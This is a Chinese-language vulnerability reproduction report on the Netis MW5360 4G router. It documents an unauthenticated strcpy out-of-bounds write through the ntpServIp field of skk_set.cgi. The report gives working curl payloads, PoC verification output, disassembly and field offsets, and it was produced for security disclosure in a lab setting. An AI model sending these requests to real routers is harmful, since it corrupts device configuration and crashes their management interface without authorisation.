# VULN-mw5360-42-oobw-settbl-ntpservip —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set/ntpServIp type2 分支 strcpy MIB 越界写（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE）→ `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790
  → `loop_set` 0x4193b4 → `CGI_SET_FUNC_MAP`（0x43b2a0）的 `time_set` 表项（0x43b6c4）
  → `setTblList` 0x41653c → `loop_setTbl` 0x41552c 的 **type 2 分支 0x415ee0**
  （0x415f0c `jal strcpy`）
- 类型：**未认证 MIB 越界写**（CWE-787 / CWE-120）——`loop_setTbl` 的 type 2 分支
  把原始 form 值 `strcpy(pMib + desc.offset, value)`，**没有长度检查，也没有格式校验**；
  `ntpServIp` 描述符的字段大小只有 128 字节（offset 0x11f8），form 值超过 127 字节就写进
  紧随其后的 MIB 字段（`ddnsEnabled` 0x1278、`ddnsType` 0x1279、`ddnsDomainName` 0x127a、
  `ddnsUsername` 0x12fa、`ddnsPassword` 0x131a、`pingWdogEnable` 0x133a、`pingWdogIp` 0x133b …）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ntpServIp=<129/200/800 个 'A'>&CountryStr=RU`
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-23 / VULN-mw5360-41**：那两条是 `loop_setTbl` 的 **type 16 Base64**
    分支（0x416020..0x416064，`Base64decode` 后 strcpy 解码串；23 写 32 字节的
    urlFilterList `comment` 字段，41 把 0x100 栈缓冲写穿）。本条是 **type 2 分支**（0x415ee0）：
    直接 `strcpy` 原始 form 值到 128 字节 MIB 字段，不经过 base64，也完全不碰栈缓冲。
  - 不是 **VULN-mw5360-34**（cscripts `time.sh` 把 `ntpServIp` 字符串不加引号拼进
    `ntp -s -z ... -h %s &` 的命令注入）：同字段不同二进制、不同函数、不同机制；
    本条只申报 `netis.cgi` `loop_setTbl` type 2 分支的 MIB 越界写。
  - 不是 **CVE-2026-152159**（`loop_setTbl` 的 IP 地址分支 0x415f8c，type 6，0x100 栈缓冲）。
- 可观察现象（对照 → 触发，全部由未认证的 `skk_get.cgi?...routerState` JSON 读回）：
  - 基线：`ntpServIp` = `"time.windows.com"`（16 B）、`ddnsEnabled` = `"0"`、
    `ddnsType` = `"0"`、`ddnsDomainName` = `"aG9zdC5keW5kbnMub3Jn"`
    （base64("host.dyndns.org")）
  - 对照 1：`ntpServIp` = `"1.1.1.1"`（9 B）→ HTTP 200 `["SUCCESS"]`，读回一致，其余字段不变
  - 对照 2：`ntpServIp` = `'B'*128`（正好等于 128 字节字段；NUL 落在 0x1278 的
    `ddnsEnabled`，而它本来就是 0）→ `["SUCCESS"]`，`ddnsEnabled` 仍 `"0"`、
    `ddnsDomainName` 不变，无 segv
  - 触发 1：`ntpServIp` = `'A'*129` → `["SUCCESS"]`，读回 **`ddnsEnabled` = `"65"`**
    （0x41 = 'A' 落在 MIB 0x1278）——越界写的第一手证据
  - 触发 2：`ntpServIp` = `'A'*200` → `["SUCCESS"]`，读回 `ddnsEnabled` = `"65"`、
    `ddnsType` = `"65"`、**`ddnsDomainName` = base64('A'*70)**（96 个字符，`QUFB...`）
    ——写入穿过相邻字段
  - 触发 3：`ntpServIp` = `'A'*800` → POST 仍 `["SUCCESS"]`；紧随其后的
    `GET skk_get.cgi?...routerState` 返回 **截断的 JSON（3686 字节）**，
    `/var/log/boa.log` 新增 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；
    再发一次 GET 同样截断、segv 行再 +1（MIB 里的破坏是持久的）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-42-oobw-settbl-ntpservip.pcap` —— **240 帧**真实抓包，135424 字节，
    sha256 `8a15e4297b41ff09579daa5df66fcf068e989b55a832d93f84dcf6399d941c11`
  - `poc/vuln-mw5360-42-oobw-settbl-ntpservip.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发；越界写直接改写 MIB 邻接字段；越界长度够大时持久地
把 `skk_get.cgi` 打死，同一请求重复触发）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：按「未认证稳定崩掉 CGI 子进程」的 A:H 记分。越界写可直接改 MIB 配置字段
（Integrity 可观测），未测到代码执行，故不按 C/I 取更高分。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：MIB 里被写的字节持久保留（跨请求/跨进程）。
  注意 `skk_get` 崩掉**不会**留下 `skk_set` 的全局锁（崩后 `skk_set` 仍返回 `["SUCCESS"]`，
  见 §5.4）；所以不必像 VULN-23/41 那样只能崩一次。
- 触发字段：`mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ntpServIp=<payload>&CountryStr=RU`。`time_set=1` 是 `CGI_SET_FUNC_MAP` 的键
  （`get_form_value(params,"time_set")`）；`ntpServIp` 是同一 `mib_table` 里 type 2 的
  字符串字段（`time_set` 表项 f4=0，没有校验/转换钩子）。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200 `["SUCCESS"]`；区别在
  `skk_get` 读回的业务字段值、以及崩溃后 `skk_get` 响应被截断 + boa.log 的 segv 行。
- 实测边界（另起全新容器逐长度探，不属本次抓包运行；`ntpServIp='A'*N`）：

| N | POST 响应 | skk_get routerState 读回 | 崩溃 |
|---|---|---|---|
| 9 (`1.1.1.1`)、127、128 | `["SUCCESS"]` | 无可见变化（NUL 落在 ddnsEnabled=0） | 无 |
| 129 | `["SUCCESS"]` | `ddnsEnabled`=`"65"` | 无 |
| 130 | `["SUCCESS"]` | `ddnsEnabled`=`"65"`、`ddnsType`=`"65"`、`ddnsDomainName` 空 | 无 |
| 200 | `["SUCCESS"]` | `ddnsEnabled`=`"65"`、`ddnsType`=`"65"`、`ddnsDomainName`=base64('A'*70) | 无 |
| 800 | `["SUCCESS"]` | JSON 截断（约 3.6 KB） | `skk_get.cgi` segv_handler 行；再次 GET 复发 |
| 1600 / 2000 / 4000 / 8000 / 16000 | `["SUCCESS"]` | 200 空 body | `qemu: uncaught target signal 11`（无 segv_handler 行） |

  - 阈值解释：`ntpServIp` 字段 0x11f8 起 128 字节到 0x1278；`strcpy` 写 N 字节 + NUL。
    N=128 的 NUL 正好落在 0x1278（`ddnsEnabled`，默认 0，看不出变化）；N=129 的第一个 'A'
    落在 0x1278 → `ddnsEnabled`=65。N=200 写到 0x11f8+199=0x12bf，`ddnsDomainName`
    （0x127a 起）得到 0x127a..0x12bf = 70 个 'A'（base64 后 96 字符）。
  - 崩溃点不在 `skk_set`（它每次都是 `["SUCCESS"]`），而在随后读 MIB 的 getter：
    N=800 把 `ddnsDomainName` 等字段写成很长、无 NUL 的串，`skk_get` 序列化时崩
    （唤醒的是 getter 侧既有条目 VULN-mw5360-24 的 `loop_getTbl` Base64encode 栈溢出路径；
    本条只申报 `loop_setTbl` type 2 的越界写本身）。
- 只测了 `ntpServIp` 这一个 type 2 字段（time_set 路径）；同表的其它 type 2 字段
  （如 `pingWdogIp` 0x133b、`lanIpAddr` 等）走同一个 0x415ee0 分支，未逐个出 PoC。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_v41_12 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56589->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_v41_12 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56589`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_v41_12 "$IMG"
PORT=$(docker port mw5360_v41_12 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 一体化抓包 + 严格验证（本次 pcap 的来源）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-42-oobw-settbl-ntpservip.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-42-oobw-settbl-ntpservip \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-42-oobw-settbl-ntpservip.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-42-oobw-settbl-ntpservip \
    --nonce RV-13ac2d3a9d7f1331913780fa --update-manifest
```

手工最小复现（curl）：

```bash
# 触发 1：129 字节 -> ddnsEnabled 变 "65"
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ntpServIp=$(python3 -c 'print("A"*129)')&CountryStr=RU"
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState" \
  | grep -o '"ddnsEnabled":"[0-9]*"'
# 触发 3（新容器）：800 字节 -> 后续 skk_get 截断 + segv_handler 行
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ntpServIp=$(python3 -c 'print("A"*800)')&CountryStr=RU"
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState" | wc -c
docker exec mw5360_v41_12 /hostbin/busybox sh -c 'tail -1 /var/log/boa.log'
#   -> ./skk_get.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-42-oobw-settbl-ntpservip.pcap`；帧数 **240**；135424 字节；
  sha256 `8a15e4297b41ff09579daa5df66fcf068e989b55a832d93f84dcf6399d941c11`
- nonce：`RV-13ac2d3a9d7f1331913780fa`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现 **13**
  次 = 本次 13 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 240 / lo0 / `tcp port 56589`）
- 逐流摘要（`tshark -r ... -d tcp.port==56589,http -Y http`）：

| frame | 流 | 内容 |
|---|---|---|
| 5 / 23 | 0 | `GET ...routerState` → 200（未登录 `login_flag=0`） |
| 32 / 37 | 1 | `POST skk_set.cgi`（对照 1，`ntpServIp="1.1.1.1"`）→ 200 `["SUCCESS"]` |
| 45 / 65 | 2 | `GET ...routerState` → 200（读回：ntpServIp=1.1.1.1，ddnsEnabled=0） |
| 74 / 79 | 3 | `POST skk_set.cgi`（对照 2，`ntpServIp='B'*128`）→ 200 `["SUCCESS"]` |
| 87 / 103 | 4 | `GET ...routerState` → 200（读回 128 字节 B，ddnsEnabled 仍 0） |
| 112 / 117 | 5 | `POST skk_set.cgi`（触发 1，`'A'*129`）→ 200 `["SUCCESS"]` |
| 125 / 145 | 6 | `GET ...routerState` → 200（`ddnsEnabled`=65） |
| 155 / 159 | 7 | `POST skk_set.cgi`（触发 2，`'A'*200`）→ 200 `["SUCCESS"]` |
| 167 / 187 | 8 | `GET ...routerState` → 200（ddnsEnabled=65、ddnsType=65、ddnsDomainName=base64('A'*70)） |
| 196 / 201 | 9 | `POST skk_set.cgi`（触发 3，`'A'*800`）→ 200 `["SUCCESS"]` |
| 209 / 213 | 10 | `GET ...routerState` → 200，**截断 JSON（3686 B）**（getter 崩掉） |
| 221 / 225 | 11 | `GET ...routerState` → 200，再次截断（崩后 MIB 破坏持久） |
| 233 / 235 | 12 | `GET /login.html` → 200（boa 仍活） |

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --capture-port` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: ntpServIp='1.1.1.1' (9 B) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: ntpServIp reads back as '1.1.1.1', ddnsEnabled unchanged, no segv_handler line: HTTP 200 ntpServIp='1.1.1.1' ddnsEnabled='0'
[PASS] control: 9-byte ntpServIp adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: ntpServIp='B'*128 (exactly the 128-byte field, NUL on ddnsEnabled) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 128 bytes read back, ddnsEnabled still '0', ddnsDomainName unchanged, no segv_handler line: HTTP 200 ntpServIp_len=128 ddnsEnabled='0' ddnsDomainName='aG9zdC5keW5kbnMub3Jn'
[PASS] control: 128-byte ntpServIp adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ntpServIp='A'*129 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] trigger: OOB byte visible — ddnsEnabled == '65' (0x41='A' at MIB 0x1278, the field right after the 128-byte ntpServIp): HTTP 200 ddnsEnabled='65' ntpServIp_len=129
[PASS] trigger: ntpServIp='A'*200 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] trigger: the write runs through neighbouring fields — ddnsEnabled='65', ddnsType='65', ddnsDomainName=base64('A'*70): HTTP 200 ddnsEnabled='65' ddnsType='65' ddnsDomainName_len=96
[PASS] trigger: ntpServIp='A'*800 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] trigger: the next GET skk_get routerState is truncated (corrupted field kills the getter): HTTP 200 len=3686 tail='FBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQQ==",'
[PASS] trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV): segv_count 0->1 tail=/bin/script/start_wifi.sh: line 5: syntax error: unexpected "(" | ./skk_get.cgi(segv_handler+0x40)[0x4071d0]
[PASS] persistent: a second GET skk_get routerState is truncated again and boa.log gains another segv_handler line: HTTP 200 len=3686 segv_count 1->2
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 ntpServIp='A'*129 ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；
boa 仍在服务 `/login.html`（200）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  `time_set` 表项 0x43b6c4：name "time_set"、f1 0x4148f4 `time_set`、f2 0x41493c `time_call`、
  f3 0x4409d0 `ex_timeset`、f4 0；f1 返回 0 → 0x419594 `jal setTblList`。
- `setTblList` 0x41653c：`get_form_value(params,"wl_idx")`（0x416560）为空 → 跳过 wlan 表；
  0x4165f0..0x416618 `loop_setTbl(params, entry, 0x43d5d8 /* mib_table */,
  *(u32*)0x43b8e0 /* pMib */)`。
- `loop_setTbl` 0x41552c：每条 0x44 字节表项（name@+4 内联、type@+0x2c、offset@+0x30、
  size@+0x38、stride@+0x3a、sub@+0x3c）；0x4155a0 `skk_get_http_value(params, entry, desc)`
  → `get_form_value(params, desc+4)`（`time_set` 表项 f4=0，无转换/校验钩子）；
  0x4155d8 `sltiu t8,type,0x12` → 0x415e44 跳表 0x427ac8：**下标 2 → 0x415ee0**。
- type 2 分支（0x415ee0..0x415f14，无长度检查、无格式检查）：

```
00415ef8  lw    t8, 0x30(t8)      ; descriptor.offset
00415efc  lw    v0, 0x1e4($fp)    ; pMib
00415f00  addu  t8, v0, t8
00415f04  move  a0, t8            ; dst = pMib + offset
00415f08  lw    a1, 0x34($fp)     ; raw form value
00415f0c  jal   strcpy            ; PLT 0x429a50
```

- `ntpServIp` 描述符（libapmib.so 的 0x44 字节 MIB 描述符表，记录 @ 文件偏移 0x3a99c，
  名称内联在 +4）：**type = 2、offset = 0x11f8、size = 128、stride = 1**。
  相邻字段（同表，按 offset）：`ntpTimeZone` 0x11f0（8，type16）；
  `ntpServIp` 0x11f8（128，type2）；`ddnsEnabled` 0x1278（1）；`ddnsType` 0x1279（1）；
  `ddnsDomainName` 0x127a（128，type16）；`ddnsUsername` 0x12fa（32，type16）；
  `ddnsPassword` 0x131a（32，type16）；`pingWdogEnable` 0x133a；`pingWdogIp` 0x133b（128）。
  运行时偏移被实测确认：N=129 → 0x1278 = 'A'（ddnsEnabled 65）；N=200 → 0x127a 起 70 个 'A'
  （ddnsDomainName 的 JSON 是 base64，恰好 96 字符）。
- 对比：type 16（0x416020）走 Base64decode + strcpy；本条 type 2 直接 strcpy 原始 form 值。

### 5.4 边界/旁路观测（不属本次抓包）

见 §2 的逐长度表。补充两点：
- 崩后 `skk_set` 仍 `["SUCCESS"]`（没有全局锁残留；`skk_get` 崩不落锁）。
- 崩后 `skk_get` 再发一次仍截断、segv 行再 +1（MIB 破坏持久，是同一个进程外存储）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `ntpServIp="1.1.1.1"`（9 B） | `["SUCCESS"]`、无越界、无 segv | `["SUCCESS"]`、读回一致、segv 仍 0 |
| 对照 2 | `ntpServIp='B'*128`（正好字段大小） | `["SUCCESS"]`、无可见越界、无 segv | `["SUCCESS"]`、ddnsEnabled 仍 `"0"`、segv 仍 0 |
| 触发 1 | `ntpServIp='A'*129` | `ddnsEnabled` 被写成 'A'（65） | `ddnsEnabled="65"` |
| 触发 2 | `ntpServIp='A'*200` | 穿过 ddnsType / ddnsDomainName | `ddnsEnabled="65"`、`ddnsType="65"`、`ddnsDomainName`=base64('A'*70) |
| 触发 3 | `ntpServIp='A'*800` | 后续 skk_get 崩 | skk_get 截断 3686 B；boa.log `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；再 GET 复发 |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不越界 + 触发把可读回的业务字段写坏（MIB 越界写实证）+
更大长度持久崩掉 skk_get（日志有 segv_handler 行）」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：只到「改 MIB 字段 + 崩掉 skk_get」；没有把越界写变成可控执行，故 CVSS
  按 A:H 记 7.5。
- **崩溃不是 skk_set 自己**：`skk_set` 对 N=800 仍 `["SUCCESS"]`；崩溃发生在随后的 getter
  （`skk_get`），它走的是既有条目 VULN-mw5360-24 的 getter 侧路径。本条申报的是
  `loop_setTbl` type 2 分支的 MIB 越界写本身，以及它能稳定兑现的「一次写、随后 getter 崩」。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **未穷举字段**：只做了 `ntpServIp`（time_set 路径）。同表其它 type 2 字段
  （`pingWdogIp` 等）走同一分支，未逐个出 PoC。
- **未测写入后的下游行为**：被改写的 `ddnsEnabled`/`ddnsDomainName` 等是否会在 DDNS 脚本
  里产生进一步后果（例如命令注入）未测。
- **`ntpServIp` 字段同时是 VULN-mw5360-34 的载体**：那条是 cscripts `time.sh` 的命令注入；
  本条与它不共享根因（一个是 shell 拼接，一个是 `loop_setTbl` 无界 strcpy）。
- **抓包窗口完整**：本次 pcap 覆盖全部 13 个请求（含最后的 `/login.html` 200）。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`
- `libapmib.so` 的 MIB 描述符表：`ntpServIp` 记录 @ 文件偏移 0x3a99c（type 2 / offset 0x11f8 /
  size 128）、`ddnsDomainName` 0x127a size 128 type 16、`pingWdogIp` 0x133b size 128
- 同固件其他交付：`REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（type 16 分支的 MIB 越界写）、
  `REPORT-VULN-mw5360-41-stkof-settbl-ntptimezone.md`（type 16 分支的 0x100 栈缓冲溢出）、
  `REPORT-VULN-mw5360-34-cmdinj-ntpservip.md`（同字段的 cscripts 命令注入）、
  `REPORT-VULN-mw5360-24-stkof-loopgettbl-domainname.md`（getter 侧 Base64encode 栈溢出）
